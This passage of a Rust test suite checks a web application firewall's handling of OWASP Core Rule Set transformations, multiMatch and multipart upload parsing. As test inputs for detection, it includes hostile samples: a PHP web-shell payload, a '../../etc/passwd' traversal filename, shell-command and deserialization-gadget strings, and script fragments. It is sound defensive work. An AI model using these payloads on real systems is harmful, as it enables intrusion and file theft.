    /// * CRS-920610 — `REQUEST_URI_RAW`, `t:none`: a raw `#` is a fragment, an
    ///   escaped `%23` is an ordinary URL.
    /// * CRS-941181 — `ARGS`, `t:...urlDecodeUni...`: `-->` must be caught
    ///   however it is spelled.  `--%3E` used to sail straight through.
    /// * CRS-920230 — `ARGS`, `t:none`: `%[0-9a-fA-F]{2}` in a value the parser
    ///   has already decoded means *double* encoding.  Run against the raw
    ///   query it fired on every ordinary escape instead.
    #[test]
    fn declared_transformations_decide_what_a_pattern_sees() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let query = |q: &'static str| {
            let mut ctx = make_ctx_with_query(q);
            ctx.headers.insert("host".to_owned(), "shop.example.com".to_owned());
            ctx
        };

        // CRS-920610: raw surface, no transformation.
        let raw_probe = |path: &'static str| Probe {
            label: "hash",
            method: "GET",
            path,
            query: "",
            body: "",
            headers: BROWSER,
        };
        assert_eq!(verdict(&checker, &raw_probe("/docs/chapter%231.html"), 1), None);
        assert_eq!(
            verdict(&checker, &raw_probe("/docs/chapter#1.html"), 1).as_deref(),
            Some("CRS-920610")
        );

        // CRS-941181: `@contains -->` behind a decode chain.
        for spelling in ["c=-->", "c=--%3E", "c=%2D%2D%3E"] {
            assert!(
                fires(&checker, "CRS-941181", &query(spelling)),
                "CRS-941181 must see through {spelling}"
            );
        }
        assert!(!fires(&checker, "CRS-941181", &query("c=safe")));

        // CRS-920230: double encoding, not "any encoding".
        assert!(
            fires(&checker, "CRS-920230", &query("x=%2525")),
            "a surviving escape is double encoding"
        );
        for ordinary in ["x=100%25", "x=a%20b", "x=%E4%B8%AD%E6%96%87", "x=50%"] {
            assert!(
                !fires(&checker, "CRS-920230", &query(ordinary)),
                "CRS-920230 must not fire on {ordinary}"
            );
        }

        // `t:lowercase` is what makes an all-lower-case CRS pattern meet real
        // mixed-case traffic; CRS-944120's chain needs both halves.
        //
        // Both halves have to be in **one** parameter.  The chain link reads
        // `MATCHED_VARS`, i.e. the value the head matched, so upstream requires
        // one `ARGS` member to carry the gadget name *and* the process-spawn
        // word.  This test used to spread them over two parameters
        // (`cls=InvokerTransformer&cmd=Runtime.exec`) and passed only because
        // the engine handed the rule the whole query string — the very defect
        // per-parameter `ARGS` removes.
        assert!(fires(
            &checker,
            "CRS-944120",
            &query("payload=InvokerTransformer+Runtime.exec")
        ));
        assert!(fires(
            &checker,
            "CRS-944120",
            &query("payload=%49nvokerTransformer+%52untime.exec")
        ));
        assert!(!fires(&checker, "CRS-944120", &query("payload=Harmless+Runtime")));
        // Two parameters no longer satisfy the chain, exactly as upstream.
        assert!(!fires(
            &checker,
            "CRS-944120",
            &query("cls=InvokerTransformer&cmd=Runtime.exec")
        ));
    }

    /// A `t:` the engine cannot perform drops the rule and names itself in the
    /// startup diagnostics.  Silently skipping the step would run the pattern
    /// against a value it was not written for.
    #[test]
    fn an_unimplemented_transformation_rejects_the_rule() {
        let yaml = concat!(
            "version: \"1.0\"\nrules:\n  - id: TEST-T\n    name: t\n    category: test\n",
            "    severity: critical\n    paranoia: 1\n    field: query\n    operator: regex\n",
            "    value: abc\n    transform:\n      - lowercase\n      - sha1\n    action: block\n"
        );
        let checker = OWASPCheck::from_yaml(yaml);
        assert_eq!(checker.rule_count(), 0, "the rule must not be enforced");
        let summary = checker.load_summary();
        assert_eq!(summary.count(RejectCategory::UnsupportedTransformation), 1);
        let rendered = summary
            .rejected
            .first()
            .map(|r| r.reason.to_string())
            .unwrap_or_default();
        assert!(rendered.contains("t:sha1"), "the WARN must name the gap: {rendered}");
        assert!(rendered.contains("head"), "and where it is: {rendered}");
    }

    /// `t:` is an ordered list, not a set.
    #[test]
    fn transformation_order_is_preserved() {
        let rule = |steps: &str| {
            format!(
                concat!(
                    "version: \"1.0\"\nrules:\n  - id: TEST-ORDER\n    name: t\n    category: test\n",
                    "    severity: critical\n    paranoia: 1\n    field: header_referer\n",
                    "    operator: regex\n    value: '^ab$'\n    transform:\n{}    action: block\n"
                ),
                steps
            )
        };
        // `%41` is `A`.  Decoding first and then lower-casing yields `ab`;
        // lower-casing first leaves `%41b`, which the decode turns into `Ab`.
        let ctx = make_ctx_with_header("referer", "%41b");
        let decode_then_lower = OWASPCheck::from_yaml(&rule("      - urlDecodeUni\n      - lowercase\n"));
        let lower_then_decode = OWASPCheck::from_yaml(&rule("      - lowercase\n      - urlDecodeUni\n"));
        assert_eq!(decode_then_lower.rule_count(), 1);
        assert_eq!(lower_then_decode.rule_count(), 1);
        assert!(decode_then_lower.check(&ctx).is_some(), "urlDecodeUni then lowercase");
        assert!(lower_then_decode.check(&ctx).is_none(), "lowercase then urlDecodeUni");
    }

    /// Each transformation against the behaviour `ModSecurity` documents for it.
    #[test]
    fn transformations_match_their_modsecurity_definitions() {
        let chain = |name: &str| {
            TransformChain::compile("test", &[name.to_owned()]).unwrap_or_else(|e| panic!("t:{name}: {e}"))
        };
        let cases: &[(&str, &str, &str)] = &[
            ("lowercase", "AbC", "abc"),
            ("urlDecodeUni", "%3Cscript%3E", "<script>"),
            ("urlDecodeUni", "a+b", "a b"),
            // IIS `%uXXXX`: low byte, with the full-width ASCII fold.
            ("urlDecodeUni", "%u003Cscript", "<script"),
            ("urlDecodeUni", "%uff1cscript", "<script"),
            // Non-strict: a broken escape survives.
            ("urlDecodeUni", "100%25 and 50%", "100% and 50%"),
            ("htmlEntityDecode", "&lt;script&gt;", "<script>"),
            ("htmlEntityDecode", "&#60;&#x3e;", "<>"),
            ("htmlEntityDecode", "&amp&quot", "&\""),
            ("jsDecode", r"\x3cscript\x3e", "<script>"),
            ("jsDecode", r"<b>", "<b>"),
            ("jsDecode", r"al\ert", "alert"),
            ("jsDecode", r"\101\102", "AB"),
            ("cssDecode", r"ex\70 ression", "expression"),
            ("cssDecode", r"\3c script", "<script"),
            // A backslash before a non-hex character simply disappears; before a
            // hex one it starts an escape, so `\e` is `\x0e`, not the letter.
            ("cssDecode", r"ex\pression", "expression"),
            ("cssDecode", r"al\ert", "al\u{0e}rt"),
            ("escapeSeqDecode", r"a\tb\x41", "a\tbA"),
            ("escapeSeqDecode", r"\101", "A"),
            ("utf8toUnicode", "中", "%u4e2d"),
            ("removeNulls", "a\u{0}b", "ab"),
            ("removeWhitespace", " a\tb\nc ", "abc"),
            ("compressWhitespace", "a  \t\n b", "a b"),
            ("replaceComments", "sel/*x*/ect", "sel ect"),
            ("replaceComments", "sel/*unterminated", "sel "),
            ("removeCommentsChar", "sel/*ect--x#y", "selectxy"),
            ("normalizePath", "/a/./b//c", "/a/b/c"),
            ("normalizePath", "/a/b/../c", "/a/c"),
            ("normalizePath", "../a", "../a"),
            ("normalizePathWin", r"\a\.\b\..\c", "/a/c"),
            ("cmdLine", "N\"e\"T   use", "net use"),
            ("cmdLine", "cat ,;/etc/passwd", "cat/etc/passwd"),
            ("base64Decode", "PHNjcmlwdD4=", "<script>"),
            ("length", "abcd", "4"),
        ];
        for (name, input, want) in cases {
            let got = chain(name).apply(input).unwrap_or_else(|| (*input).to_owned());
            assert_eq!(&got, want, "t:{name} on {input:?}");
        }
        // A no-op must stay a no-op: that is what keeps the hot path allocation
        // free, and reporting a change that was not made would defeat it.
        for (name, input) in [
            ("lowercase", "already lower"),
            ("urlDecodeUni", "nothing to decode"),
            ("htmlEntityDecode", "plain text"),
            ("jsDecode", "plain text"),
            ("cssDecode", "plain text"),
            ("normalizePath", "/plain/path"),
            ("removeNulls", "plain"),
            ("compressWhitespace", "a b"),
            ("escapeSeqDecode", "plain text"),
            ("utf8toUnicode", "plain ascii"),
            ("replaceComments", "no comments here"),
        ] {
            assert!(chain(name).apply(input).is_none(), "t:{name} must borrow for {input:?}");
        }
    }

    /// A one-rule set reading the `Referer` header (which the parser does not
    /// decode) through `transform`, with `multi_match` as given and `extra`
    /// appended to the rule (a chain, a capture).
    fn multi_match_rule(id: &str, multi_match: bool, pattern: &str, transform: &[&str], extra: &str) -> String {
        let steps = transform.iter().fold(String::new(), |mut out, t| {
            let _ = writeln!(out, "      - {t}");
            out
        });
        format!(
            "version: \"1.0\"\nrules:\n  - id: {id}\n    name: t\n    category: test\n    \
             severity: critical\n    paranoia: 1\n    field: header_referer\n    operator: regex\n    \
             value: '{pattern}'\n    transform:\n{steps}    multi_match: {multi_match}\n{extra}    \
             action: block\n"
        )
    }

    /// `multiMatch` tests the untransformed value and each changed form, so a
    /// value whose final form is noise still meets a pattern written for its
    /// plain form. Without it only the final form is tested.
    #[test]
    fn multi_match_tests_every_form_the_chain_passes_through() {
        // `abc` is base64 alphabet: `t:base64Decode` turns it into two bytes of
        // noise. `YWJj` is the base64 of `abc`.
        let single = OWASPCheck::from_yaml(&multi_match_rule("TEST-SINGLE", false, "^abc$", &["base64Decode"], ""));
        let multi = OWASPCheck::from_yaml(&multi_match_rule("TEST-MULTI", true, "^abc$", &["base64Decode"], ""));
        assert_eq!((single.rule_count(), multi.rule_count()), (1, 1));

        let plain = make_ctx_with_header("referer", "abc");
        assert!(!fires(&single, "TEST-SINGLE", &plain), "the final form is noise");
        assert!(fires(&multi, "TEST-MULTI", &plain), "the untransformed form matches");

        // The final form keeps matching in both modes.
        let encoded = make_ctx_with_header("referer", "YWJj");
        assert!(fires(&single, "TEST-SINGLE", &encoded));
        assert!(fires(&multi, "TEST-MULTI", &encoded));

        // An intermediate form, neither first nor last: `ABC` → lowercase
        // `abc` → base64 noise.
        let steps = ["lowercase", "base64Decode"];
        let single = OWASPCheck::from_yaml(&multi_match_rule("TEST-SINGLE", false, "^abc$", &steps, ""));
        let multi = OWASPCheck::from_yaml(&multi_match_rule("TEST-MULTI", true, "^abc$", &steps, ""));
        let upper = make_ctx_with_header("referer", "ABC");
        assert!(!fires(&single, "TEST-SINGLE", &upper));
        assert!(fires(&multi, "TEST-MULTI", &upper), "the lower-cased form matches");

        // And nothing matches that no form matches.
        assert!(!fires(&multi, "TEST-MULTI", &make_ctx_with_header("referer", "xyz")));
    }

    /// A step that leaves the value alone is not a form of its own, so a chain
    /// of N steps is tested at most N + 1 times per value; and the final form
    /// the single-match path tests is always among the forms tested.
    #[test]
    fn multi_match_tests_only_the_forms_a_step_changed() {
        let chain = |names: &[&str]| {
            let names: Vec<String> = names.iter().map(|n| (*n).to_owned()).collect();
            TransformChain::compile("test", &names).unwrap_or_else(|e| panic!("{names:?}: {e}"))
        };
        let crs_934100 = chain(&[
            "urlDecodeUni",
            "jsDecode",
            "removeWhitespace",
            "base64Decode",
            "urlDecodeUni",
            "jsDecode",
            "removeWhitespace",
        ]);
        // Nothing to decode, no whitespace: of the steps up to and including
        // `t:base64Decode`, only that one changes it. (What the later steps
        // make of the decoded noise depends on the noise.)
        let up_to_base64 = chain(&["urlDecodeUni", "jsDecode", "removeWhitespace", "base64Decode"]);
        assert_eq!(up_to_base64.stages("plainword").len(), 1);
        assert!(crs_934100.stages("plainword").len() <= 4);
        // `t:base64Decode` keeps only the leading base64 run, so a value that
        // starts outside the alphabet decodes to nothing: a change, tested as
        // the empty form.
        assert_eq!(up_to_base64.stages("..._"), vec![String::new()]);
        // A value no step changes is tested once, as before `multiMatch`.
        let crs_942500 = chain(&["urlDecodeUni"]);
        assert_eq!(crs_942500.stages("plain text"), Vec::<String>::new());
        assert!(crs_942500.apply("plain text").is_none());

        let lower_decode = chain(&["lowercase", "urlDecodeUni", "removeNulls"]);
        assert_eq!(
            lower_decode.stages("ABC%41"),
            vec!["abc%41".to_owned(), "abcA".to_owned()],
            "one form per changing step, in chain order; removeNulls changed nothing"
        );
        // A step that rewrites the bytes into the text it read is no change.
        assert_eq!(chain(&["urlDecodeUni"]).stages("100%zz"), Vec::<String>::new());

        let inputs = [
            "plainword",
            "a b\tc",
            "%41%42",
            "this.constructor('x')",
            "\\x61\\u0062",
            "W\u{0}HO AM I",
            "",
            "中文 %e4%b8%ad",
        ];
        for steps in [
            &[
                "urlDecodeUni",
                "jsDecode",
                "base64Decode",
                "urlDecodeUni",
                "jsDecode",
                "replaceComments",
            ][..],
            &["utf8toUnicode", "urlDecodeUni", "removeNulls", "cmdLine"][..],
            &["urlDecodeUni", "replaceComments"][..],
            &["lowercase", "lowercase", "lowercase"][..],
        ] {
            let chain = chain(steps);
            for input in inputs {
                let stages = chain.stages(input);
                assert!(stages.len() <= steps.len(), "{steps:?} on {input:?}: {stages:?}");
                let last = stages.last().map_or(input, String::as_str);
                assert_eq!(
                    chain.apply(input).as_deref().unwrap_or(input),
                    last,
                    "{steps:?} on {input:?}: the final form must be the last one tested"
                );
                assert!(
                    stages.windows(2).all(|pair| pair.first() != pair.get(1))
                        && stages.first().map(String::as_str) != Some(input),
                    "{steps:?} on {input:?}: a form must differ from the one before it: {stages:?}"
                );
            }
        }
        // `lowercase` thrice changes the value once.
        assert_eq!(chain(&["lowercase", "lowercase", "lowercase"]).stages("AB").len(), 1);
    }

    /// The text a chained `multiMatch` head hands its chain is the form the
    /// operator matched, as `ModSecurity` records it in `MATCHED_VAR` and takes
    /// `TX:N` from it: neither the bytes off the wire nor the final form when
    /// an earlier form was the one that matched.
    #[test]
    fn a_multi_match_hit_carries_the_form_that_matched() {
        let matched = |want: &str| {
            format!("    chain:\n      - field: matched_value\n        operator: equals\n        value: {want}\n")
        };
        // The untransformed form matched; the chain sees `abc`, not the noise.
        let plain = OWASPCheck::from_yaml(&multi_match_rule(
            "TEST-HIT",
            true,
            "^abc$",
            &["base64Decode"],
            &matched("abc"),
        ));
        assert_eq!(plain.rule_count(), 1);
        assert!(fires(&plain, "TEST-HIT", &make_ctx_with_header("referer", "abc")));
        assert!(fires(&plain, "TEST-HIT", &make_ctx_with_header("referer", "YWJj")));
        // The raw `YWJj` never matched, so it is not what the chain sees.
        let raw = OWASPCheck::from_yaml(&multi_match_rule(
            "TEST-HIT",
            true,
            "^abc$",
            &["base64Decode"],
            &matched("YWJj"),
        ));
        assert!(!fires(&raw, "TEST-HIT", &make_ctx_with_header("referer", "YWJj")));

        // Captures come from the form that matched: `A-B` lower-cased.
        let capture = OWASPCheck::from_yaml(&multi_match_rule(
            "TEST-CAPTURE",
            true,
            "^([a-z])-([a-z])$",
            &["lowercase", "base64Decode"],
            "    capture: true\n    chain:\n      - field: tx:1\n        operator: equals\n        value: a\n",
        ));
        assert_eq!(capture.rule_count(), 1);
        assert!(fires(&capture, "TEST-CAPTURE", &make_ctx_with_header("referer", "A-B")));
        assert!(!fires(
            &capture,
            "TEST-CAPTURE",
            &make_ctx_with_header("referer", "B-A")
        ));
    }

    /// `multi_match` on a chain link applies to that link, as `multiMatch` on
    /// a chained `SecRule` line does.
    #[test]
    fn multi_match_on_a_chain_link_applies_to_the_link() {
        let rule = |multi_match: bool| {
            format!(
                "version: \"1.0\"\nrules:\n  - id: TEST-LINK\n    name: t\n    category: test\n    \
                 severity: critical\n    paranoia: 1\n    field: method\n    operator: equals\n    \
                 value: GET\n    chain:\n      - field: header_referer\n        operator: regex\n        \
                 value: '^abc$'\n        transform:\n          - base64Decode\n        \
                 multi_match: {multi_match}\n    action: block\n"
            )
        };
        let ctx = make_ctx_with_header("referer", "abc");
        let single = OWASPCheck::from_yaml(&rule(false));
        let multi = OWASPCheck::from_yaml(&rule(true));
        assert_eq!((single.rule_count(), multi.rule_count()), (1, 1));
        assert!(!fires(&single, "TEST-LINK", &ctx));
        assert!(fires(&multi, "TEST-LINK", &ctx));
    }

    /// A `multiMatch` rule and a single-match rule sharing one interned chain
    /// read separate memos within one request, so neither changes what the
    /// other tests.
    #[test]
    fn multi_match_and_single_match_rules_share_a_chain_without_sharing_answers() {
        let yaml = format!(
            "{}{}",
            multi_match_rule("TEST-MULTI", true, "^abc$", &["base64Decode"], ""),
            multi_match_rule("TEST-SINGLE", false, "^abc$", &["base64Decode"], "")
                .trim_start_matches("version: \"1.0\"\nrules:\n")
        );
        let checker = OWASPCheck::from_yaml(&yaml);
        assert_eq!(checker.rule_count(), 2);
        let ids = |ctx: &RequestCtx| {
            let view = RequestView::new(ctx);
            checker
                .rules
                .iter()
                .filter(|r| r.matches(&view))
                .map(|r| r.id.as_str())
                .collect::<Vec<_>>()
        };
        assert_eq!(ids(&make_ctx_with_header("referer", "abc")), vec!["TEST-MULTI"]);
        assert_eq!(
            ids(&make_ctx_with_header("referer", "YWJj")),
            vec!["TEST-MULTI", "TEST-SINGLE"]
        );
    }

    /// The forms of one value are remembered per chain: two `multiMatch` rules
    /// with different chains on the same value in one request each test their
    /// own chain's forms, whichever runs first.
    #[test]
    fn multi_match_rules_with_different_chains_keep_their_own_forms() {
        let yaml = format!(
            "{}{}",
            multi_match_rule("TEST-LOWER", true, "^ywjj$", &["lowercase"], ""),
            multi_match_rule("TEST-BASE64", true, "^abc$", &["base64Decode"], "")
                .trim_start_matches("version: \"1.0\"\nrules:\n")
        );
        let checker = OWASPCheck::from_yaml(&yaml);
        assert_eq!(checker.rule_count(), 2);
        // `YWJj` lower-cases to `ywjj` and base64-decodes to `abc`: each rule
        // matches only through its own chain's form.
        let ctx = make_ctx_with_header("referer", "YWJj");
        for order in [[0, 1], [1, 0]] {
            let view = RequestView::new(&ctx);
            let fired: Vec<&str> = order
                .iter()
                .filter_map(|&i| checker.rules.get(i))
                .filter(|r| r.matches(&view))
                .map(|r| r.id.as_str())
                .collect();
            assert_eq!(fired.len(), 2, "order {order:?}: only {fired:?} fired");
        }
    }

    /// A negated operator under `multiMatch` holds when some form fails the
    /// pattern, as upstream negates each operator call (`ModSecurity` v2
    /// `execute_operator` applies `op_negated` per form; libmodsecurity v3
    /// runs the operator once per form). So `!@rx` with `multiMatch` fires
    /// unless every form matches, where the single-match path asks only
    /// whether the final form fails.
    #[test]
    fn a_negated_multi_match_operator_holds_when_any_form_fails_it() {
        let negated = |multi_match: bool, pattern: &str, transform: &[&str], extra: &str| {
            let yaml = multi_match_rule("TEST-NEG", multi_match, pattern, transform, extra)
                .replace("    action: block", "    negate: true\n    action: block");
            let checker = OWASPCheck::from_yaml(&yaml);
            assert_eq!(checker.rule_count(), 1);
            checker
        };

        // `YWJj` fails `^abc$`; its decoded form `abc` passes it. One failing
        // form is enough under `multiMatch`; the single-match path sees only
        // `abc`.
        let encoded = make_ctx_with_header("referer", "YWJj");
        let multi = negated(true, "^abc$", &["base64Decode"], "");
        let single = negated(false, "^abc$", &["base64Decode"], "");
        assert!(
            fires(&multi, "TEST-NEG", &encoded),
            "the untransformed form fails the pattern"
        );
        assert!(!fires(&single, "TEST-NEG", &encoded), "the final form passes it");

        // Every form passes: neither fires. No form passes: both fire.
        let multi = negated(true, "(?i)^abc$", &["lowercase"], "");
        let single = negated(false, "(?i)^abc$", &["lowercase"], "");
        let upper = make_ctx_with_header("referer", "ABC");
        assert!(!fires(&multi, "TEST-NEG", &upper), "`ABC` and `abc` both pass");
        assert!(!fires(&single, "TEST-NEG", &upper));
        let other = make_ctx_with_header("referer", "ABD");
        assert!(fires(&multi, "TEST-NEG", &other));
        assert!(fires(&single, "TEST-NEG", &other));

        // A chained rule: the hit is the form for which the negated operator
        // held, which is the text upstream records as `MATCHED_VAR`.
        let matched = |want: &str| {
            format!("    chain:\n      - field: matched_value\n        operator: equals\n        value: {want}\n")
        };
        let raw = negated(true, "^abc$", &["base64Decode"], &matched("YWJj"));
        let decoded = negated(true, "^abc$", &["base64Decode"], &matched("abc"));
        assert!(fires(&raw, "TEST-NEG", &encoded));
        assert!(
            !fires(&decoded, "TEST-NEG", &encoded),
            "`abc` passed the pattern, so it is no hit"
        );
    }

    /// The shipped rule set: exactly the eight rules upstream marks
    /// `multiMatch` are loaded with it, on their head.
    #[test]
    fn shipped_multi_match_rules_are_loaded_with_the_flag() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let mut flagged: Vec<&str> = checker
            .rules
            .iter()
            .filter(|r| r.head.multi_match)
            .map(|r| r.id.as_str())
            .collect();
        flagged.sort_unstable();
        assert_eq!(
            flagged,
            vec![
                "CRS-930110",
                "CRS-934100",
                "CRS-934101",
                "CRS-934130",
                "CRS-934160",
                "CRS-942100",
                "CRS-942131",
                "CRS-942500"
            ]
        );
        assert!(
            checker
                .rules
                .iter()
                .chain(&checker.response_rules)
                .all(|r| r.chain.iter().all(|link| !link.multi_match)),
            "no shipped chain link declares multiMatch"
        );
    }

    /// A `multipart/form-data` envelope is not `ARGS`.
    ///
    /// Upstream parses it into `ARGS_POST` / `FILES`; the per-part
    /// `Content-Type:` header never reaches an `ARGS` rule, and handing it over
    /// makes CRS-921120 (`[\n\r]...content-type:`, `t:lowercase`) read every
    /// file upload as a response-splitting attack.
    #[test]
    fn a_multipart_envelope_is_parsed_into_its_parts() {
        let boundary = "----WebKitFormBoundaryABC";
        let upload = |body: &str, paranoia: u8| {
            let mut ctx = make_ctx_with_body(body, paranoia);
            ctx.headers.insert(
                "content-type".to_owned(),
                format!("multipart/form-data; boundary={boundary}"),
            );
            ctx
        };
        let benign = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; \
             filename=\"report.pdf\"\r\nContent-Type: application/pdf\r\n\r\n%PDF-1.4 hello\r\n\
             --{boundary}--\r\n"
        );
        let ctx = upload(&benign, 2);
        let view = RequestView::new(&ctx);
        assert_eq!(
            view.body.as_ref(),
            "file\nreport.pdf",
            "the quoted parameter values, not the envelope and not the file's content"
        );

        let checker = OWASPCheck::from_directory(&crs_dir());
        assert!(
            !fires(&checker, "CRS-921120", &ctx),
            "an ordinary upload is not a response-splitting attack"
        );

        // A payload really inside a part is still seen.
        let hostile = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"c\"\r\n\r\n\
             <?php system($_GET['c']); ?>\r\n--{boundary}--\r\n"
        );
        assert!(
            checker.check(&upload(&hostile, 1)).is_some(),
            "a web shell in a part payload must still be caught"
        );
        // So is one hidden in a part's file name, which upstream reads through
        // `FILES_NAMES`.
        let traversal = format!(
            "--{boundary}\r\nContent-Disposition: form-data; name=\"f\"; \
             filename=\"../../etc/passwd\"\r\n\r\nx\r\n--{boundary}--\r\n"
        );
        assert!(
            checker.check(&upload(&traversal, 1)).is_some(),
            "a traversal file name must still be caught"
        );
    }

    /// A `POST` of `body` as `multipart/form-data`, evaluated at `paranoia`.
    fn multipart_ctx(boundary: &str, body: &str, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx_with_body(body, paranoia);
        ctx.headers.insert(
            "content-type".to_owned(),
            format!("multipart/form-data; boundary={boundary}"),
        );
        ctx
    }

    /// The `FILES` family reaches the rules that name it, and only those.
    ///
    /// Each of these fires on nothing but a part's file name, which is the
    /// whole reason the surface exists: CRS-933110's pattern is
    /// `.*\.ph(?:p\d*|tml|ar|ps|t|pt)\.*$`, and the only faithful reading of it
    /// is "the uploaded file is called `x.php`". Run against any wider surface
    /// it says "the request mentions a `.php` anywhere", which is every request
    /// to a PHP site.
    #[test]
    fn the_files_surfaces_back_the_upload_name_rules() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let upload = |disposition: &str, paranoia: u8| {
            let body = format!("--b\r\nContent-Disposition: form-data; {disposition}\r\n\r\nx\r\n--b--\r\n");
            multipart_ctx("b", &body, paranoia)
        };

        for (id, disposition, paranoia) in [
            // `FILES`: the file name itself.
            ("CRS-933110", "name=\"f\"; filename=\"shell.php\"", 1),
            ("CRS-944140", "name=\"f\"; filename=\"shell.jsp\"", 1),
            ("CRS-932180", "name=\"f\"; filename=\".htaccess\"", 1),
            ("CRS-933220", "name=\"f\"; filename=\"sess_abcdefghij0123456789\"", 1),
            // `FILES_NAMES`: the form field the file was submitted under.
            ("CRS-920121", "name=\"fi;le\"; filename=\"ok.txt\"", 2),
            ("CRS-920120", "name=\"fi;le\"; filename=\"ok.txt\"", 1),
            ("CRS-920120", "name=\"f\"; filename=\"1.j\\s\\p\"", 1),
        ] {
            let ctx = upload(disposition, paranoia);
            assert!(fires(&checker, id, &ctx), "{id} must fire for {disposition}");
        }

        // The same names in the URL, the query and an ordinary form body are
        // *not* uploads and must not reach any of them.
        let mut url = make_ctx("POST", "/uploads/shell.php", 0);
        url.query = "file=sess_abcdefghij0123456789&next=/x/.htaccess".to_owned();
        for id in ["CRS-933110", "CRS-932180", "CRS-933220", "CRS-944140", "CRS-920120"] {
            assert!(!fires(&checker, id, &url), "{id} must not read the URL or query");
        }
    }

    /// `MULTIPART_PART_HEADERS` is the part's header text, one value per line.
    #[test]
    fn multipart_part_headers_back_the_922_rules() {
        let checker = OWASPCheck::from_directory(&crs_dir());

        // CRS-922120: `Content-Transfer-Encoding` was deprecated by RFC 7578.
        let deprecated = "--b\r\nContent-Disposition: form-data; name=\"f\"\r\n\
                          Content-Transfer-Encoding: 8bit\r\n\r\nhi\r\n--b--\r\n";
        assert!(fires(&checker, "CRS-922120", &multipart_ctx("b", deprecated, 1)));

        // CRS-922130: a byte outside \x21-\x7E in a header name.
        let control = "--b\r\n\x0eContent-Disposition: form-data; name=\"f\"; filename=\"1.php\"\r\n\
                       Content-Disposition: form-data; name=\"post\"\r\n\r\nx\r\n--b--\r\n";
        assert!(fires(&checker, "CRS-922130", &multipart_ctx("b", control, 1)));

        // Neither fires on a part whose headers are ordinary — including the
        // `Content-Type:` line every browser sends, which is what the old
        // whole-envelope approximation used to trip over.
        let ordinary = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.pdf\"\r\n\
                        Content-Type: application/pdf\r\n\r\n%PDF-1.4\r\n--b--\r\n";
        let ctx = multipart_ctx("b", ordinary, 1);
        assert!(!fires(&checker, "CRS-922120", &ctx));
        assert!(!fires(&checker, "CRS-922130", &ctx));
    }

    /// Ordinary uploads must not be blocked. This is the regression the whole
    /// `FILES` change is judged by: CRS-920120 is a **negated** rule, so a file
    /// name the parser reads differently from upstream does not fail to match,
    /// it matches *everything*.
    #[test]
    fn benign_uploads_are_not_blocked() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let bodies = [
            // A plain single-file upload.
            "--b\r\nContent-Disposition: form-data; name=\"avatar\"; filename=\"photo.jpg\"\r\n\
             Content-Type: image/jpeg\r\n\r\n\u{ffff}JFIF binary bytes\r\n--b--\r\n",
            // A non-ASCII file name, which `[^\"';=\x5c]` admits and a broken
            // decode would not.
            "--b\r\nContent-Disposition: form-data; name=\"文件\"; filename=\"年度报告 2026.pdf\"\r\n\
             Content-Type: application/pdf\r\n\r\n%PDF-1.7 ...\r\n--b--\r\n",
            // Several files plus ordinary text fields, as a real form posts.
            //
            // The field names are `doc1` / `doc2` and not PHP's `docs[]`
            // spelling on purpose: `docs[]` trips CRS-932240 at PL2 through the
            // *body* surface, because `payload_surface` joins each part's
            // values with a newline and the rule's `[\[-\]]+[\s\x0b]*` bridges
            // it. That predates this parser (the previous reconstruction joined
            // the same way) and is not a `FILES` behaviour — CRS-932240 reads
            // `args+body+cookies+cookies_names`. Left out of this test so a real
            // regression here cannot hide behind a known unrelated one.
            "--b\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nQuarterly report\r\n\
             --b\r\nContent-Disposition: form-data; name=\"doc1\"; filename=\"q1.pdf\"\r\n\
             Content-Type: application/pdf\r\n\r\n%PDF-1.7 a\r\n\
             --b\r\nContent-Disposition: form-data; name=\"doc2\"; filename=\"q2 (final).xlsx\"\r\n\
             Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet\r\n\r\nPK\u{3}\u{4}\r\n\
             --b\r\nContent-Disposition: form-data; name=\"submit\"\r\n\r\nSave\r\n--b--\r\n",
            // The empty file input a browser sends for an untouched field.
            "--b\r\nContent-Disposition: form-data; name=\"attachment\"; filename=\"\"\r\n\
             Content-Type: application/octet-stream\r\n\r\n\r\n--b--\r\n",
            // LF-only line endings, which some clients still emit.
            "--b\nContent-Disposition: form-data; name=\"f\"; filename=\"notes.txt\"\n\nhello\n--b--\n",
        ];
        for paranoia in [1u8, 2, 4] {
            for body in bodies {
                let ctx = multipart_ctx("b", body, paranoia);
                assert!(
                    checker.check(&ctx).is_none(),
                    "PL{paranoia}: benign upload blocked: {:?}",
                    checker.check(&ctx)
                );
            }
        }
    }

    /// A real binary upload is not an attack, and the rule set must be able to
    /// say so about bytes it has no say over.
    ///
    /// [`Self::benign_uploads_are_not_blocked`] uses hand-written stand-ins for
    /// file content (`%PDF-1.7 ...`), which is exactly the content a false
    /// positive hides behind: the failure mode is *density*, not any particular
    /// byte. A JPEG's entropy-coded segment is a uniform draw over 0..=255, so
    /// every two-byte SQL operator (`||`, `<<`, `--`, `';`) and every shell
    /// construct (`${`, `$(`, backtick) occurs in it as a matter of arithmetic —
    /// a 16 KB file contains each of them several times over.
    ///
    /// The fixture below is that argument made deterministic: every byte value,
    /// in an order that plants the specific sequences the PL1/PL2 SQL injection,
    /// RCE, PHP and XSS rules hunt for. Before file content was withheld from the
    /// parameter surface this blocked at PL1, and so did every real PDF and JPEG
    /// measured against it.
    #[test]
    fn a_binary_upload_is_not_an_attack() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        // The literals are what a regex engine finds in high-entropy bytes, not
        // an attempt at an attack: an operator, a comment introducer, a brace
        // expansion, a variable interpolation, a tag opener, a NUL.
        let mut content = String::from("||<<--';${$(`\0<x\"*,z/*!*/#\n\x0b~7@@v If( 0x41414141");
        for byte in 0u8..=255 {
            content.push(char::from(byte));
        }
        content.push_str(&content.clone());
        let body = format!(
            "--b\r\nContent-Disposition: form-data; name=\"doc\"; filename=\"report.pdf\"\r\n\
             Content-Type: application/pdf\r\n\r\n{content}\r\n--b--\r\n"
        );
        for paranoia in [1u8, 2, 4] {
            let ctx = multipart_ctx("b", &body, paranoia);
            assert!(
                checker.check(&ctx).is_none(),
                "PL{paranoia}: binary upload blocked: {:?}",
                checker.check(&ctx)
            );
        }

        // The same bytes submitted as an ordinary form field are a parameter,
